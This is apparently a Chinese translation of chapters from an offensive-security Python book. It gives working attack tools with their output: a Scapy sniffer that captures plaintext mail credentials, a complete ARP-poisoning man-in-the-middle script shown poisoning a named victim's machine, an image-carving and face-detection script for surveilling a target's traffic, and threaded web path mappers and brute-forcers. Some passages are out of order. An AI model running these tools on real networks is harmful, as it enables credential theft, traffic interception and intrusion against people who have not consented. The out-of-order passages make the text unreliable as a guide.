现在让我们用我们的扫描器对本地网络进行扫描。你可以使用Linux或Windows，因为结果将是一样的。在我的例子中，我所在本地机器的IP地址是192.168.0.187，所以我将扫描器设置为扫描192.168.0.0/24。如果你运行扫描器时输出太嘈杂，只需注释掉所有打印语句，只保留最后一个告诉你哪些主机正在响应的语句。

### NETADDR模块

我们的扫描器将使用一个名为netaddr的第三方库，它将允许我们输入像192.168.0.0/24这样的子网掩码，并让我们的扫描器适当地处理它。从这里下载该库：http://code.google.com/p/netaddr/downloads/list

或者，如果你在第1章中安装了Python setup tools包，你只需从命令提示符执行以下命令：

```
easy_install netaddr
```

netaddr模块使得处理子网和寻址变得非常容易。例如，你可以使用IPNetwork对象运行如下简单测试：

```
ip_address = "192.168.112.3"

if ip_address in IPNetwork("192.168.112.0/24"):
    print True
```

或者，如果你想向整个网络发送数据包，可以创建简单的迭代器：

```
for ip in IPNetwork("192.168.112.1/24"):
    s = socket.socket()
    s.connect((ip, 25))
    # send mail packets
```

这将大大简化你处理整个网络时的编程工作，并且它非常适合我们的主机发现工具。安装完成后，你就可以继续了。

```
c:\Python27\python.exe scanner.py
Host Up: 192.168.0.1
Host Up: 192.168.0.190
Host Up: 192.168.0.192
Host Up: 192.168.0.195
```

对于像我执行的这样的快速扫描，只需几秒钟就能得到结果。通过将这些IP地址与我家庭路由器中的DHCP表进行交叉引用，我能够验证结果是准确的。你可以轻松扩展本章所学的内容来解码TCP和UDP数据包，并围绕它构建额外的工具。这个扫描器对于我们在第7章将开始构建的木马框架也很有用。这将允许部署的木马扫描本地网络以寻找额外的目标。现在我们已经掌握了网络在高层和低层如何工作的基础知识，让我们探索一个非常成熟的Python库，名为Scapy。

# 4

## 用SCAPY掌控网络

偶尔，你会遇到一个如此精心设计、令人惊叹的Python库，以至于专门用一整章来介绍它也无法完全展现其价值。Philippe Biondi在数据包操作库Scapy中创造了这样一个库。你可能会在读完本章后意识到，我让你在前两章做了很多工作，而这些工作本可以用一两行Scapy代码完成。Scapy功能强大且灵活，其可能性几乎是无限的。我们将通过嗅探以窃取纯文本电子邮件凭据，然后对网络上的目标机器进行ARP投毒以便嗅探其流量，来体验一下。最后，我们将演示如何扩展Scapy的PCAP处理功能，从HTTP流量中提取图像，然后对它们进行人脸检测，以确定图像中是否有人类存在。

我建议你在 Linux 系统下使用 Scapy，因为它的设计初衷就是与 Linux 配合工作。虽然最新版的 Scapy 也支持 Windows，¹ 但在本章中，我将假设你使用的是已完整安装 Scapy 的 Kali 虚拟机。如果你尚未安装 Scapy，请访问 http://www.secdev.org/projects/scapy/ 进行安装。

### 窃取电子邮件凭据

你已经花了一些时间深入了解 Python 中的嗅探技术。现在，让我们来熟悉 Scapy 用于嗅探数据包并解析其内容的接口。我们将构建一个非常简单的嗅探器，用于捕获 SMTP、POP3 和 IMAP 的凭据。稍后，通过将我们的嗅探器与地址解析协议（ARP）投毒中间人（MITM）攻击相结合，我们可以轻松地从网络上的其他机器窃取凭据。当然，这种技术可以应用于任何协议，或者简单地捕获所有流量并将其存储到 PCAP 文件中进行分析，我们也将对此进行演示。

为了感受 Scapy 的用法，让我们先构建一个骨架嗅探器，它仅仅解析并转储数据包。名为 `sniff` 的函数如下所示：

```
sniff(filter="",iface="any",prn=function,count=N)
```

`filter` 参数允许我们为 Scapy 嗅探的数据包指定一个 BPF（Wireshark 风格）过滤器，可以留空以嗅探所有数据包。例如，要嗅探所有 HTTP 数据包，你会使用 BPF 过滤器 `tcp port 80`。`iface` 参数告诉嗅探器在哪个网络接口上嗅探；如果留空，Scapy 将在所有接口上嗅探。`prn` 参数指定一个回调函数，该函数将为每个匹配过滤器的数据包被调用，并且回调函数接收数据包对象作为其唯一参数。`count` 参数指定你想要嗅探多少个数据包；如果留空，Scapy 将无限期地嗅探。

让我们从创建一个简单的嗅探器开始，它嗅探一个数据包并转储其内容。然后我们将扩展它，只嗅探与电子邮件相关的命令。打开 `mail_sniffer.py` 并输入以下代码：

```
from scapy.all import *

# our packet callback
def packet_callback(packet):
    print packet.show()

# fire up our sniffer
sniff(prn=packet_callback,count=1)
```

我们首先定义回调函数，该函数将接收每个嗅探到的数据包 ❶，然后简单地告诉 Scapy 开始在所有接口上嗅探，不进行任何过滤 ❷。现在让我们运行这个脚本，你应该会看到类似下面的输出。

```
$ python2.7 mail_sniffer.py
WARNING: No route found for IPv6 destination :: (no default route?)
### [ Ethernet ]###
    dst         = 10:40:f3:ab:71:02
    src         = 00:18:e7:ff:5c:f8
    type        = 0x800
### [ IP ]###
    version     = 4L
    ihl         = 5L
    tos         = 0x0
    len         = 52
    id          = 35232
    flags       = DF
    frag        = 0L
    ttl         = 51
    proto       = tcp
    chksum      = 0x4a51
    src         = 195.91.239.8
    dst         = 192.168.0.198
    \options    \n### [ TCP ]###
    sport       = etlservicemgr
    dport       = 54000
    seq         = 4154787032
    ack         = 2619128538
    dataofs     = 8L
    reserved    = 0L
    flags       = A
    window      = 330
    chksum      = 0x80a2
    urgptr      = 0
    options     = [('NOP', None), ('NOP', None), ('Timestamp', (1960913461, 764897985))]

None
```

这简直太简单了！我们可以看到，当网络上接收到第一个数据包时，我们的回调函数使用了内置函数 `packet.show()` 来显示数据包内容并解析一些协议信息。使用 `show()` 是在编写脚本时进行调试的好方法，可以确保你捕获到了想要的输出。

现在我们的基本嗅探器已经运行起来了，让我们应用一个过滤器，并在回调函数中添加一些逻辑，以提取与电子邮件相关的认证字符串。

```
from scapy.all import *

# our packet callback
def packet_callback(packet):

    if packet[TCP].payload:

        mail_packet = str(packet[TCP].payload)

        if "user" in mail_packet.lower() or "pass" in mail_packet.lower():

            print "[*] Server: %s" % packet[IP].dst
            print "[*] %s" % packet[TCP].payload

# fire up our sniffer
sniff(filter="tcp port 110 or tcp port 25 or tcp port 143",prn=packet_callback,store=0)
```

这里的内容非常直接。我们修改了 `sniff` 函数，添加了一个过滤器，只包含发往常用邮件端口 110（POP3）、143（IMAP）和 SMTP（25）的流量 ❹。我们还使用了一个名为 `store` 的新参数，当设置为 0 时，确保 Scapy 不会将数据包保存在内存中。如果你打算长期运行嗅探器，使用这个参数是个好主意，这样你就不会消耗大量的 RAM。当我们的回调函数被调用时，我们检查它是否有数据负载 ❶，以及负载是否包含典型的 USER 或 PASS 邮件命令 ❷。如果我们检测到认证字符串，我们就打印出我们发送到的服务器以及数据包的实际数据字节 ❸。

### 试运行

以下是我尝试将邮件客户端连接到一个虚拟电子邮件账户时的一些示例输出：

```
[*] Server: 25.57.168.12
[*] USER jms
[*] Server: 25.57.168.12
[*] PASS justin
[*] Server: 25.57.168.12
[*] USER jms
[*] Server: 25.57.168.12
[*] PASS test
```

你可以看到，我的邮件客户端正尝试登录到 25.57.168.12 的服务器，并以明文形式在网络上发送凭据。这是一个非常简单的例子，展示了如何将一个 Scapy 嗅探脚本转变为渗透测试中的实用工具。

嗅探自己的流量可能很有趣，但和朋友一起嗅探总是更好，所以让我们来看看如何执行 ARP 投毒攻击来嗅探同一网络上目标机器的流量。

### 使用 Scapy 进行 ARP 缓存投毒

ARP 投毒是黑客工具箱中最古老但最有效的技巧之一。简单来说，我们将说服目标机器我们已经成为了它的网关，同时我们也会说服网关，为了到达目标机器，所有流量都必须经过我们。网络上的每台计算机都维护一个 ARP 缓存，该缓存存储了与本地网络上 IP 地址匹配的最新 MAC 地址，我们将用我们控制的条目来投毒这个缓存，以实现这种攻击。由于地址解析协议和 ARP 投毒在其他众多材料中都有介绍，我将留给你自己去做必要的研究，以从更底层理解这种攻击是如何工作的。

现在我们知道需要做什么了，让我们将其付诸实践。当我测试这个时，我攻击了一台真实的 Windows 机器，并使用我的 Kali 虚拟机作为攻击机。我也在连接到无线接入点的各种移动设备上测试过这段代码，效果很好。我们要做的第一件事是检查目标 Windows 机器上的 ARP 缓存，以便稍后可以看到我们的攻击效果。查看以下内容，了解如何在你的 Windows 虚拟机上检查 ARP 缓存。

```
C:\Users\Clare> ipconfig

Windows IP Configuration

Wireless LAN adapter Wireless Network Connection:

   Connection-specific DNS Suffix  . : gateway.pace.com
   Link-local IPv6 Address . . . . . : fe80::34a0:48cd:579:a3d9%11
   IPv4 Address. . . . . . . . . . . : 172.16.1.71
   Subnet Mask . . . . . . . . . . . : 255.255.255.0
   Default Gateway . . . . . . . . . : 172.16.1.254

C:\Users\Clare> arp -a

Interface: 172.16.1.71 --- 0xb

  Internet Address      Physical Address      Type
  172.16.1.254          3c-ea-4f-2b-41-f9     dynamic
  172.16.1.255          ff-ff-ff-ff-ff-ff     static
  224.0.0.22            01-00-5e-00-00-16     static
  224.0.0.251           01-00-5e-00-00-fb     static
  224.0.0.252           01-00-5e-00-00-fc     static
  255.255.255.255       ff-ff-ff-ff-ff-ff     static
```

现在我们可以看到，网关 IP 地址 ① 是 172.16.1.254，其关联的 ARP 缓存条目 ② 的 MAC 地址是 3c-ea-4f-2b-41-f9。我们将记下这一点，因为我们可以在攻击进行时查看 ARP 缓存，并看到我们已经更改了网关的注册MAC地址。既然我们已经知道了网关和目标IP地址，现在就开始编写ARP欺骗脚本。新建一个Python文件，命名为*arper.py*，并输入以下代码：

```python
from scapy.all import *
import os
import sys
import threading
import signal

interface    = "en1"
target_ip    = "172.16.1.71"
gateway_ip   = "172.16.1.254"
packet_count = 1000

# set our interface
conf.iface = interface

# turn off output
conf.verb  = 0

print "[*] Setting up %s" % interface

gateway_mac = get_mac(gateway_ip)

if gateway_mac is None:
    print "[!!!] Failed to get gateway MAC. Exiting."
    sys.exit(0)
else:
    print "[*] Gateway %s is at %s" % (gateway_ip,gateway_mac)

target_mac = get_mac(target_ip)

if target_mac is None:
    print "[!!!] Failed to get target MAC. Exiting."
    sys.exit(0)
else:
    print "[*] Target %s is at %s" % (target_ip,target_mac)

# start poison thread
poison_thread = threading.Thread(target = poison_target, args = \
                                (gateway_ip, gateway_mac,target_ip,target_mac))
poison_thread.start()

try:
    print "[*] Starting sniffer for %d packets" % packet_count

    bpf_filter  = "ip host %s" % target_ip
    packets = sniff(count=packet_count,filter=bpf_filter,iface=interface)

    # write out the captured packets
    wrpcap('arper.pcap', packets)

    # restore the network
    restore_target(gateway_ip, gateway_mac, target_ip, target_mac)

except KeyboardInterrupt:
    # restore the network
    restore_target(gateway_ip, gateway_mac, target_ip, target_mac)
    sys.exit(0)
```

这是我们攻击的主要设置部分。我们首先使用一个名为`get_mac`的函数（稍后会实现）来解析网关❶和目标IP地址❷对应的MAC地址。完成这一步后，我们启动第二个线程来开始实际的ARP欺骗攻击❸。在主线程中，我们启动一个嗅探器❹，它将使用BPF过滤器捕获预设数量的数据包，仅捕获目标IP地址的流量。当所有数据包都被捕获后，我们将它们写入❺一个PCAP文件，以便在Wireshark中打开或使用我们即将编写的图像提取脚本进行处理。攻击结束后，我们调用`restore_target`函数❻，该函数负责将网络恢复到ARP欺骗发生之前的状态。现在，让我们在之前的代码块上方输入以下代码，添加支持函数：

```python
def restore_target(gateway_ip, gateway_mac, target_ip, target_mac):

    # slightly different method using send
    print "[*] Restoring target..."
    send(ARP(op=2, psrc=gateway_ip, pdst=target_ip,
             hwdst="ff:ff:ff:ff:ff:ff", hwsrc=gateway_mac), count=5)
    send(ARP(op=2, psrc=target_ip, pdst=gateway_ip,
             hwdst="ff:ff:ff:ff:ff:ff", hwsrc=target_mac), count=5)

    # signals the main thread to exit
    os.kill(os.getpid(), signal.SIGINT)

def get_mac(ip_address):

    responses, unanswered = \
        srp(Ether(dst="ff:ff:ff:ff:ff:ff")/ARP(pdst=ip_address),
            timeout=2, retry=10)

    # return the MAC address from a response
    for s, r in responses:
        return r[Ether].src

    return None
```

```python
def poison_target(gateway_ip,gateway_mac,target_ip,target_mac):

    poison_target = ARP()
    poison_target.op   = 2
    poison_target.psrc = gateway_ip
    poison_target.pdst = target_ip
    poison_target.hwdst= target_mac

    poison_gateway = ARP()
    poison_gateway.op   = 2
    poison_gateway.psrc = target_ip
    poison_gateway.pdst = gateway_ip
    poison_gateway.hwdst= gateway_mac

    print "[*] Beginning the ARP poison. [CTRL-C to stop]"

    while True:
        try:
            send(poison_target)
            send(poison_gateway)

            time.sleep(2)
        except KeyboardInterrupt:
            restore_target(gateway_ip,gateway_mac,target_ip,target_mac)

    print "[*] ARP poison attack finished."
    return
```

这就是实际攻击的核心部分。我们的`restore_target`函数只是向网络广播地址❶发送适当的ARP数据包，以重置网关和目标机器的ARP缓存。我们还向主线程❷发送一个退出信号，这在我们的欺骗线程遇到问题或你按下键盘上的CTRL-C时会很有用。我们的`get_mac`函数负责使用`srp`（发送和接收数据包）函数❸向指定的IP地址发送ARP请求，以解析与之关联的MAC地址。我们的`poison_target`函数构建ARP请求，同时欺骗目标IP❹和网关❺。通过同时欺骗网关和目标IP地址，我们可以看到进出目标的流量。我们持续循环发送这些ARP请求❻，以确保在攻击期间相应的ARP缓存条目保持被欺骗的状态。

让我们来试试这个厉害的工具吧！

### 初步测试

在开始之前，我们需要先告诉本地主机我们可以将数据包转发到网关和目标IP地址。如果你使用的是Kali虚拟机，请在终端中输入以下命令：

```
#:> echo 1 > /proc/sys/net/ipv4/ip_forward
```

如果你是苹果系统的忠实用户，请使用以下命令：

```
fanboy:tmp justin$ sudo sysctl -w net.inet.ip.forwarding=1
```

现在我们已经设置了IP转发，让我们启动脚本并检查目标机器的ARP缓存。从你的攻击机器上，以root权限运行以下命令：

```
fanboy:tmp justin$ sudo python2.7 arper.py
WARNING: No route found for IPv6 destination :: (no default route?)
[*] Setting up en1
[*] Gateway 172.16.1.254 is at 3c:ea:4f:2b:41:f9
[*] Target 172.16.1.71 is at 00:22:5f:ec:38:3d
[*] Beginning the ARP poison. [CTRL-C to stop]
[*] Starting sniffer for 1000 packets
```

太棒了！没有错误或其他异常。现在让我们在目标机器上验证攻击效果：

```
C:\Users\Clare> arp -a

Interface: 172.16.1.71 --- 0xb
  Internet Address      Physical Address      Type
  172.16.1.64           10-40-f3-ab-71-02     dynamic
  172.16.1.254          10-40-f3-ab-71-02     dynamic
  172.16.1.255          ff-ff-ff-ff-ff-ff     static
  224.0.0.22            01-00-5e-00-00-16     static
  224.0.0.251           01-00-5e-00-00-fb     static
  224.0.0.252           01-00-5e-00-00-fc     static
  255.255.255.255       ff-ff-ff-ff-ff-ff     static
```

你现在可以看到，可怜的Clare（嫁给黑客不容易，黑客工作也不轻松，等等）的ARP缓存已经被欺骗了，网关现在与攻击计算机具有相同的MAC地址。你可以清楚地看到，在网关条目上方，我正从172.16.1.64发起攻击。当攻击完成数据包捕获后，你应该会在脚本所在的目录中看到一个*arper.pcap*文件。当然，你可以做很多事情，比如强制目标计算机通过本地的Burp代理所有流量，或者进行其他各种恶意操作。你可能想保留这个PCAP文件，用于下一节关于PCAP处理的内容——你永远不知道会发现什么！

### PCAP处理

Wireshark和其他类似Network Miner的工具非常适合交互式地探索数据包捕获文件，但有时你会想使用Python和Scapy来处理PCAP文件。一些很好的用例包括基于捕获的网络流量生成模糊测试用例，甚至像重放之前捕获的流量这样简单的事情。

我们将采取略有不同的方法，尝试从HTTP流量中提取图像文件。拿到这些图像文件后，我们将使用OpenCV²（一个计算机视觉工具）来尝试检测包含人脸的图像，以便缩小可能感兴趣的图像范围。我们可以使用之前的ARP欺骗脚本来生成PCAP文件，或者你可以扩展ARP欺骗嗅探器，在目标浏览时实时进行人脸检测。让我们开始输入执行PCAP分析所需的代码。打开*pic_carver.py*并输入以下代码：

```python
import re
import zlib
import cv2

from scapy.all import *

pictures_directory = "/home/justin/pic_carver/pictures"
faces_directory     = "/home/justin/pic_carver/faces"
pcap_file           = "bhp.pcap"

def http_assembler(pcap_file):

    carved_images   = 0
    faces_detected  = 0

    ❶ a = rdpcap(pcap_file)

    ❷ sessions       = a.sessions()

    for session in sessions:

        http_payload = ""

        for packet in sessions[session]:

            try:
                if packet[TCP].dport == 80 or packet[TCP].sport == 80:

                    ❸ # reassemble the stream
                    http_payload += str(packet[TCP].payload)

            except:
                pass

        ❹ headers = get_http_headers(http_payload)

        if headers is None:
            continue
```

2. 在此查看OpenCV：http://www.opencv.org/。

# 5

## 网络应用黑客技术

分析网络应用对于攻击者或渗透测试人员来说至关重要。在大多数现代网络中，网络应用构成了最大的攻击面，因此也是获取访问权限最常见的途径。有许多优秀的网络应用工具是用Python编写的，包括w3af、sqlmap等。坦率地说，像SQL注入这样的主题已经被反复讨论，而且现有的工具已经足够成熟，我们不需要重新发明轮子。相反，我们将探索使用Python与Web交互的基础知识，然后在此基础上创建侦察和暴力破解工具。你将看到HTML解析如何在创建暴力破解器、侦察工具和挖掘文本密集型网站时发挥作用。其理念是创建几个不同的工具，为你提供构建任何特定攻击场景所需的网络应用评估工具的基本技能。

### Web的Socket库：urllib2

就像使用socket库编写网络工具一样，当你创建与Web服务交互的工具时，你将使用urllib2库。让我们看看如何向No Starch Press网站发起一个非常简单的GET请求：

```python
import urllib2

❶ body = urllib2.urlopen("http://www.nostarch.com")

❷ print body.read()
```

这是向网站发起GET请求的最简单示例。请注意，我们只是从No Starch网站获取原始页面，不会执行JavaScript或其他客户端语言。我们只需将URL传递给urlopen函数❶，它会返回一个类似文件的对象，允许我们读取远程Web服务器返回的主体内容❷。然而，在大多数情况下，你可能需要更精细地控制如何发起这些请求，包括能够定义特定的头部、处理Cookie以及创建POST请求。urllib2提供了一个Request类，让你拥有这种级别的控制。下面是一个示例，展示如何使用Request类并定义自定义User-Agent HTTP头部来创建相同的GET请求：

```python
import urllib2

url = "http://www.nostarch.com"

❶ headers = {}
headers['User-Agent'] = "Googlebot"

❷ request = urllib2.Request(url, headers=headers)
❸ response = urllib2.urlopen(request)

print response.read()
response.close()
```

Request对象的构造与我们之前的示例略有不同。要创建自定义头部，你定义一个headers字典❶，这允许你设置要使用的头部键和值。在这个例子中，我们将让我们的Python脚本看起来像Googlebot。然后我们创建Request对象并传入url和headers字典❷，接着将Request对象传递给urlopen函数调用❸。这会返回一个正常的类似文件的对象，我们可以用它来读取远程网站的数据。

我们现在有了与Web服务和网站通信的基本手段，因此让我们为任何网络应用攻击或渗透测试创建一些有用的工具。

这是我们整个脚本的主要骨架逻辑，我们很快会添加支持函数。首先，我们打开PCAP文件进行处理❶。我们利用Scapy的一个美妙特性，自动将每个TCP会话❷分离到一个字典中。我们使用它并仅过滤HTTP流量，然后将所有HTTP流量的有效载荷❸连接成一个单独的缓冲区。这实际上等同于在Wireshark中右键单击并选择“跟踪TCP流”。在我们重新组装HTTP数据后，我们将其传递给我们的HTTP头部解析函数❹，这将允许我们单独检查HTTP头部。在我们验证收到的是HTTP响应中的图像后，我们提取原始图像❺并返回图像类型和图像本身的二进制主体。这不是一个万无一失的图像提取例程，但正如你将看到的，它工作得非常好。我们存储提取的图像❻，然后将文件路径传递给我们的面部检测例程❼。

```python
image, image_type = extract_image(headers, http_payload)

if image is not None and image_type is not None:

    # 存储图像
    file_name = "%s-pic_carver_%d.%s" % \
        (pcap_file, carved_images, image_type)

    fd = open("%s/%s" % \
        (pictures_directory, file_name), "wb")

    fd.write(image)
    fd.close()

    carved_images += 1

    # 现在尝试面部检测
    try:
        result = face_detect("%s/%s" % \
            (pictures_directory, file_name), file_name)

        if result is True:
            faces_detected += 1
    except:
        pass

return carved_images, faces_detected

carved_images, faces_detected = http_assembler(pcap_file)

print "Extracted: %d images" % carved_images
print "Detected: %d faces" % faces_detected
```

现在让我们通过在http_assembler函数上方添加以下代码来创建支持函数。

```python
def get_http_headers(http_payload):

    try:
        # 如果是HTTP流量，则分离头部
        headers_raw = http_payload[:http_payload.index("\r\n\r\n") + 2]

        # 分离头部
        headers = dict(re.findall(r"(?P<name>.*?): (?P<value>.*?)\r\n", headers_raw))
    except:
        return None

    if "Content-Type" not in headers:
        return None

    return headers

def extract_image(headers, http_payload):

    image = None
    image_type = None

    try:
        if "image" in headers['Content-Type']:

            # 获取图像类型和图像主体
            image_type = headers['Content-Type'].split("/")[1]

            image = http_payload[http_payload.index("\r\n\r\n") + 4:]

            # 如果检测到压缩，则解压缩图像
            try:
                if "Content-Encoding" in headers.keys():
                    if headers['Content-Encoding'] == "gzip":
                        image = zlib.decompress(image, 16 + zlib.MAX_WBITS)
                    elif headers['Content-Encoding'] == "deflate":
                        image = zlib.decompress(image)
            except:
                pass
    except:
        return None, None

    return image, image_type
```

这些支持函数帮助我们更仔细地查看从PCAP文件中检索到的HTTP数据。get_http_headers函数获取原始HTTP流量，并使用正则表达式分离出头部。extract_image函数获取HTTP头部并确定我们是否在HTTP响应中收到了图像。如果我们检测到Content-Type头部确实包含图像MIME类型，我们就分离出图像类型；如果图像在传输过程中应用了压缩，我们尝试在返回图像类型和原始图像缓冲区之前解压缩它。现在让我们加入面部检测代码，以确定我们检索到的任何图像中是否有人脸。将以下代码添加到pic_carver.py：

```python
def face_detect(path, file_name):
    img = cv2.imread(path)
    cascade = cv2.CascadeClassifier("haarcascade_frontalface_alt.xml")
    rects = cascade.detectMultiScale(img, 1.3, 4, cv2.cv.CV_HAAR_SCALE_IMAGE, (20, 20))
    if len(rects) == 0:
        return False
    rects[:, 2:] += rects[:, :2]
    # 在图像中高亮显示面部
    for x1, y1, x2, y2 in rects:
        cv2.rectangle(img, (x1, y1), (x2, y2), (127, 255, 0), 2)
    cv2.imwrite("%s/%s-%s" % (faces_directory, pcap_file, file_name), img)
    return True
```

这段代码由Chris Fidao在http://www.fideloper.com/facial-detection/慷慨分享，并由本人进行了轻微修改。使用OpenCV Python绑定，我们可以读取图像❶，然后应用一个预先训练用于检测正面朝向人脸的分类器❷。还有用于检测侧面（侧向）人脸、手、水果以及许多其他物体的分类器，你可以自己尝试。检测运行后，它将返回与图像中检测到人脸位置相对应的矩形坐标。然后我们在该区域上绘制一个实际的绿色矩形❸，并写出结果图像❹。现在让我们在你的Kali虚拟机中运行这一切。

### 实际测试

如果你还没有安装OpenCV库，请在Kali虚拟机的终端中运行以下命令（再次感谢Chris Fidao）：

```
#:> apt-get install python-opencv python-numpy python-scipy
```

这应该会安装处理我们生成图像的面部检测所需的所有必要文件。我们还需要获取面部检测训练文件，如下所示：

```
wget http://eclecti.cc/files/2008/03/haarcascade_frontalface_alt.xml
```

现在为我们的输出创建几个目录，放入一个PCAP文件，然后运行脚本。输出应该类似于这样：

```
#:> mkdir pictures
#:> mkdir faces
#:> python pic_carver.py
Extracted: 189 images
Detected: 32 faces
#:>
```

你可能会看到OpenCV产生的一些错误消息，这是因为我们输入的一些图像可能已损坏、部分下载或其格式可能不受支持。（我将构建一个健壮的图像提取和验证例程作为作业留给你。）如果你打开你的faces目录，你应该会看到许多文件，其中包含人脸，并且周围画有神奇的绿色方框。

这种技术可用于确定你的目标正在查看什么类型的内容，以及发现可能通过社会工程学实现的方法。当然，你可以将此示例扩展到超越从PCAP中提取的图像，并将其与后面章节中描述的网络爬虫和解析技术结合使用。

### 映射开源 Web 应用程序安装

诸如 Joomla、WordPress 和 Drupal 等内容管理系统和博客平台使得创建新博客或网站变得简单，并且它们在共享主机环境甚至企业网络中都相对常见。所有系统在安装、配置和补丁管理方面都有各自的挑战，这些 CMS 套件也不例外。当一位工作过度的系统管理员或不幸的 Web 开发人员没有遵循所有安全和安装程序时，攻击者就很容易获得对 Web 服务器的访问权限。

由于我们可以下载任何开源 Web 应用程序并在本地确定其文件和目录结构，因此我们可以创建一个专用的扫描器，用于搜索远程目标上所有可访问的文件。这可以找出残留的安装文件、应受 .htaccess 文件保护的目录以及其他有助于攻击者在 Web 服务器上获得立足点的有用信息。本项目还将向您介绍如何使用 Python Queue 对象，该对象允许我们构建一个大型、线程安全的项目栈，并让多个线程选取项目进行处理。这将使我们的扫描器运行得非常快。让我们打开 `web_app_mapper.py` 并输入以下代码：

```python
import Queue
import threading
import os
import urllib2

threads = 10

target = "http://www.blackhatpython.com"
directory = "/Users/justin/Downloads/joomla-3.1.1"
filters = [".jpg",".gif","png",".css"]

os.chdir(directory)

web_paths = Queue.Queue()

for r,d,f in os.walk("."):
    for files in f:
        remote_path = "%s/%s" % (r,files)
        if remote_path.startswith("."):
            remote_path = remote_path[1:]
        if os.path.splitext(files)[1] not in filters:
            web_paths.put(remote_path)

def test_remote():
    while not web_paths.empty():
        path = web_paths.get()
        url = "%s%s" % (target, path)

        request = urllib2.Request(url)
        try:
            response = urllib2.urlopen(request)
            content = response.read()

            print "[%d] => %s" % (response.code,path)
            response.close()

        except urllib2.HTTPError as error:
            #print "Failed %s" % error.code
            pass

for i in range(threads):
    print "Spawning thread: %d" % i
    t = threading.Thread(target=test_remote)
    t.start()
```

我们首先定义远程目标网站 ❶ 和我们已下载并解压 Web 应用程序的本地目录。我们还创建了一个简单的文件扩展名列表，这些是我们不感兴趣的指纹识别目标。此列表可能因目标应用程序而异。`web_paths` ❷ 变量是我们的 Queue 对象，我们将在此存储尝试在远程服务器上定位的文件。然后，我们使用 `os.walk` ❸ 函数遍历本地 Web 应用程序目录中的所有文件和目录。在遍历文件和目录时，我们构建目标文件的完整路径，并根据过滤列表进行测试，以确保我们只查找所需的文件类型。对于我们在本地找到的每个有效文件，我们将其添加到 `web_paths` Queue 中。

查看脚本底部 ❼，我们创建了多个线程（如文件顶部设置），每个线程都将调用 `test_remote` 函数。`test_remote` 函数在一个循环中运行，该循环将持续执行直到 `web_paths` Queue 为空。在循环的每次迭代中，我们从 Queue ❹ 中获取一个路径，将其添加到目标网站的基础路径中，然后尝试检索它。如果成功检索到文件，我们将输出 HTTP 状态码和文件的完整路径 ❺。如果文件未找到或受 .htaccess 文件保护，这将导致 `urllib2` 抛出错误，我们处理该错误 ❻ 以便循环可以继续执行。

### 初步测试

出于测试目的，我将 Joomla 3.1.1 安装到我的 Kali 虚拟机中，但您可以使用任何可以快速部署或已经运行的开源 Web 应用程序。当您运行 `web_app_mapper.py` 时，您应该会看到如下输出：

```
Spawning thread: 0
Spawning thread: 1
Spawning thread: 2
Spawning thread: 3
Spawning thread: 4
Spawning thread: 5
Spawning thread: 6
Spawning thread: 7
Spawning thread: 8
Spawning thread: 9
[200] => /htaccess.txt
[200] => /web.config.txt
[200] => /LICENSE.txt
[200] => /README.txt
[200] => /administrator/cache/index.html
[200] => /administrator/components/index.html
[200] => /administrator/components/com_admin/controller.php
[200] => /administrator/components/com_admin/script.php
[200] => /administrator/components/com_admin/admin.xml
[200] => /administrator/components/com_admin/admin.php
[200] => /administrator/components/com_admin/helpers/index.html
[200] => /administrator/components/com_admin/controllers/index.html
[200] => /administrator/components/com_admin/index.html
[200] => /administrator/components/com_admin/helpers/html/index.html
[200] => /administrator/components/com_admin/models/index.html
[200] => /administrator/components/com_admin/models/profile.php
[200] => /administrator/components/com_admin/controllers/profile.php
```

您可以看到我们获取了一些有效结果，包括一些 `.txt` 文件和 XML 文件。当然，您可以在脚本中构建额外的智能逻辑，只返回您感兴趣的文件——例如那些包含 *install* 一词的文件。

### 暴力破解目录和文件位置

前面的示例假设您对目标有很多了解。但在许多情况下，当您攻击自定义 Web 应用程序或大型电子商务系统时，您不会知道 Web 服务器上所有可访问的文件。通常，您会部署一个爬虫，例如 Burp Suite 中包含的爬虫，来爬取目标网站，以尽可能多地发现 Web 应用程序。然而，在许多情况下，存在配置文件、残留的开发文件、调试脚本和其他安全线索，这些可能提供敏感信息或暴露软件开发人员无意暴露的功能。发现此内容的唯一方法是使用暴力破解工具来搜索常见的文件名和目录。

我们将构建一个简单的工具，该工具将接受来自常见暴力破解器（如 DirBuster 项目<sup>1</sup> 或 SVNDigger<sup>2</sup>）的字典文件，并尝试发现目标 Web 服务器上可访问的目录和文件。与之前一样，我们将创建一个线程池，以积极尝试发现内容。让我们首先创建一些功能，从字典文件创建一个 Queue。打开一个新文件，将其命名为 *content_bruter.py*，并输入以下代码：

```python
import urllib2
import threading
import Queue
import urllib

threads        = 50
target_url     = "http://testphp.vulnweb.com"
wordlist_file  = "/tmp/all.txt" # from SVNDigger
resume         = None
user_agent     = "Mozilla/5.0 (X11; Linux x86_64; rv:19.0) Gecko/20100101~Firefox/19.0"

def build_wordlist(wordlist_file):

    # read in the word list
    fd = open(wordlist_file,"rb")
    raw_words = fd.readlines()
    fd.close()

    found_resume = False
    words        = Queue.Queue()

    for word in raw_words:

        word = word.rstrip()

        if resume is not None:

            if found_resume:
                words.put(word)
            else:
                if word == resume:
                    found_resume = True
                    print "Resuming wordlist from: %s" % resume

        else:
            words.put(word)

    return words
```

这个辅助函数非常直接。我们读取字典文件 ❶，然后开始遍历文件中的每一行 ❷。我们有一些内置功能，允许我们在网络连接中断或目标站点宕机时恢复暴力破解会话。这可以通过简单地将 `resume` 变量设置为暴力破解器尝试的最后一个路径来实现。当整个文件被解析完毕后，我们返回一个充满单词的 Queue，供我们实际的暴力破解函数使用。我们将在本章后面重用此函数。

---
<sup>1</sup> DirBuster 项目：https://www.owasp.org/index.php/Category:OWASP_DirBuster_Project
<sup>2</sup> SVNDigger 项目：https://www.mavitunasecurity.com/blog/svn-digger-better-lists-for-forced-browsing/

我们希望为暴力破解脚本提供一些基本功能。首先是能够应用一组扩展名进行测试。在某些情况下，你不仅想直接尝试 `/admin`，还想尝试 `admin.php`、`admin.inc` 和 `admin.html`。

```python
def dir_bruter(word_queue, extensions=None):
    while not word_queue.empty():
        attempt = word_queue.get()
        attempt_list = []

        # check to see if there is a file extension; if not,
        # it's a directory path we're bruting
        if "." not in attempt:
            attempt_list.append("/%s/" % attempt)
        else:
            attempt_list.append("/%s" % attempt)

        # if we want to bruteforce extensions
        if extensions:
            for extension in extensions:
                attempt_list.append("/%s%s" % (attempt, extension))

        # iterate over our list of attempts
        for brute in attempt_list:
            url = "%s%s" % (target_url, urllib.quote(brute))
            try:
                headers = {}
                headers["User-Agent"] = user_agent
                r = urllib2.Request(url, headers=headers)
                response = urllib2.urlopen(r)
                if len(response.read()):
